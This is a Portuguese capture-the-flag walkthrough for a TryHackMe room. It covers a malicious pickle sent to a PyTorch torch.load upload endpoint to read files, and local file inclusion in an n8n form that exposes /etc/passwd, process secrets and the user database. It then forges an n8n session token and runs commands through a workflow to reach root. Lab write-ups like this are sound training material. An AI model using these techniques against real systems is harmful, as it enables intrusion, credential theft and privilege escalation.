# Guia para solução da Cypheron

[Abrir a sala no TryHackMe](https://tryhackme.com/room/cypheron)

A sala reúne dois cenários. No primeiro, um serviço de classificação aceita atualizações de modelo de um fornecedor. No segundo, um orquestrador n8n recebe documentos por um formulário público. Inicie a máquina correspondente a cada tarefa antes de executar os comandos. Os IPs são diferentes e mudam a cada nova instância. Você pode usar a AttackBox ou uma máquina Linux própria conectada à VPN do TryHackMe; a segunda opção facilita conservar scripts e resultados entre sessões.

## Tarefas 1 e 2 - Modelo de classificação

### 1. Examinar o artefato fornecido

Baixe `signal_classifier.pt` pelo link da tarefa 2. O arquivo PyTorch é um ZIP. Liste seu conteúdo e inspecione os pequenos blocos de dados:

```bash
file signal_classifier.pt
unzip -l signal_classifier.pt
unzip -p signal_classifier.pt signal_classifier/data/0
```

O bloco `data/0` contém uma prova que não pertence aos pesos normais do classificador. Para conferir o papel desse bloco sem carregar o modelo, extraia `signal_classifier/data.pkl` e analise-o com `pickletools` em Python. A referência a `_calibration_constants` aponta para o armazenamento suspeito.

### 2. Enumerar o serviço e testar a atualização

Inicie a Lab Machine da tarefa 1 e substitua `<IP_MODELO>` pelo IP exibido:

```bash
export IP_MODELO=<IP_MODELO>
nmap -Pn -sT -p8000 "$IP_MODELO"
curl -s "http://$IP_MODELO:8000/"
```

A página inicial descreve `POST /classify` e `POST /vendor/push`. O primeiro recebe 16 características numéricas; o segundo recebe um artefato `.pt` e chama `torch.load` com desserialização completa. Essa operação executa instruções presentes em um pickle enviado pelo cliente.

O script [cypheron_payload.py](scripts/cypheron_payload.py) cria um pickle mínimo que abre um caminho escolhido e devolve o conteúdo como texto de uma exceção. O serviço inclui essa exceção no JSON de erro. Prove o comportamento com um arquivo inofensivo antes de consultar as pistas da tarefa:

```bash
python3 scripts/cypheron_payload.py /etc/hostname hostname.pkl
curl -s -F artifact=@hostname.pkl "http://$IP_MODELO:8000/vendor/push"

python3 scripts/cypheron_payload.py /etc/c2-hint.txt hint.pkl
curl -s -F artifact=@hint.pkl "http://$IP_MODELO:8000/vendor/push"

python3 scripts/cypheron_payload.py /flag flag.pkl
curl -s -F artifact=@flag.pkl "http://$IP_MODELO:8000/vendor/push"
```

O primeiro arquivo da aplicação fornece a segunda prova e indica onde procurar a terceira. As duas devem ser lidas no serviço da sua própria instância antes do envio à sala.

## Tarefa 3 - Nightmare

Inicie a Lab Machine desta tarefa e aguarde o serviço web abrir. Na nossa instância, a porta SSH respondeu alguns minutos antes da porta 5678; consulte esta última antes de concluir que a máquina falhou.

```bash
export IP_NIGHTMARE=<IP_NIGHTMARE>
nmap -Pn -sT -p22,5678 "$IP_NIGHTMARE"
curl -i "http://$IP_NIGHTMARE:5678/form/file-processor"
```

### 3. Ler arquivos pelo formulário

O formulário de upload também aceita JSON. No objeto `files`, o campo `field-0.filepath` pode apontar para um arquivo já presente na máquina. O script [cypheron_lfi.py](scripts/cypheron_lfi.py) monta a requisição e grava a resposta:

```bash
python3 scripts/cypheron_lfi.py "$IP_NIGHTMARE" /etc/passwd
python3 scripts/cypheron_lfi.py "$IP_NIGHTMARE" /proc/self/environ
python3 scripts/cypheron_lfi.py "$IP_NIGHTMARE" /home/node/flag-user-lfi.txt
```

O ambiente do processo contém o segredo usado para assinar a sessão do n8n. O último arquivo contém a prova de usuário.

### 4. Investigar o banco e autenticar no n8n

Leia o banco SQLite pela mesma entrada pública e identifique o usuário do n8n e o fluxo interno ativado:

```bash
python3 scripts/cypheron_lfi.py "$IP_NIGHTMARE" /home/node/.n8n/database.sqlite --output nightmare.sqlite
sqlite3 nightmare.sqlite 'SELECT id,email,password FROM user;'
sqlite3 nightmare.sqlite 'SELECT id,name,active FROM workflow_entity WHERE active=1;'
sqlite3 nightmare.sqlite 'SELECT workflowId,webhookPath,method FROM webhook_entity;'
```

O segredo da variável `N8N_USER_MANAGEMENT_JWT_SECRET`, o ID e o hash do usuário permitem calcular uma sessão para esta instância. O campo `hash` da sessão é derivado dos primeiros dez caracteres em Base64 do SHA-256 de `email:hash_da_senha`. O script [cypheron_auth.py](scripts/cypheron_auth.py) faz esse cálculo e assina o token com HS256:

```bash
export JWT_SECRET='<VALOR_LIDO_EM_PROC_SELF_ENVIRON>'
python3 scripts/cypheron_auth.py nightmare.sqlite "$JWT_SECRET" > token
python3 scripts/cypheron_api.py "$IP_NIGHTMARE" token /rest/workflows
```

Confirme `HTTP 200` e localize o fluxo `Internal Automation`. O script [cypheron_api.py](scripts/cypheron_api.py) consulta a API sem imprimir o token.

### 5. Executar o fluxo e obter a prova do host

O fluxo interno contém um nó `Execute Command` com o comando inicial `id`. O script [cypheron_workflow.py](scripts/cypheron_workflow.py) atualiza apenas esse fluxo e chama seu webhook. Leia primeiro `/setup.sh` para entender a configuração do contêiner:

```bash
python3 scripts/cypheron_workflow.py "$IP_NIGHTMARE" token 'cat /setup.sh'
```

O script de instalação configura a conta root do contêiner. O arquivo `/host-root/flag.txt` fica em um diretório do host montado no contêiner e requer essa conta. [cypheron_rootcmd.py](scripts/cypheron_rootcmd.py) lê a senha no próprio `/setup.sh`, executa `su` pelo fluxo autorizado e consulta o arquivo. O valor da senha não é embutido no script nem no guia.

```bash
python3 scripts/cypheron_rootcmd.py "$IP_NIGHTMARE" /host-root/flag.txt scripts/cypheron_workflow.py token
python3 scripts/cypheron_workflow.py "$IP_NIGHTMARE" token id
```

O segundo comando restaura o comando original do fluxo. Confira a prova retornada por `stdout` no primeiro comando e envie-a à última pergunta.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1-2 | 1 | Trojaned Model - flag do artefato | `THM{art...}` |
| 1-2 | 2 | Trojaned Model - flag do gatilho | `THM{tri...}` |
| 1-2 | 3 | Trojaned Model - flag final | `THM{neu...}` |
| 3 | 1 | Nightmare - flag inicial | `THM{nig...}` |
| 3 | 2 | Nightmare - flag final | `THM{p4g...}` |

## Arquivos auxiliares

- [cypheron_api.py](scripts/cypheron_api.py) - Consulta os endpoints da API da aplicação.
- [cypheron_auth.py](scripts/cypheron_auth.py) - Automatiza a etapa de autenticação da aplicação.
- [cypheron_lfi.py](scripts/cypheron_lfi.py) - Testa a leitura de arquivos locais pelo endpoint vulnerável.
- [cypheron_payload.py](scripts/cypheron_payload.py) - Monta a carga usada na exploração.
- [cypheron_rootcmd.py](scripts/cypheron_rootcmd.py) - Executa os comandos da etapa privilegiada.
- [cypheron_workflow.py](scripts/cypheron_workflow.py) - Encadeia as etapas da exploração em uma execução.
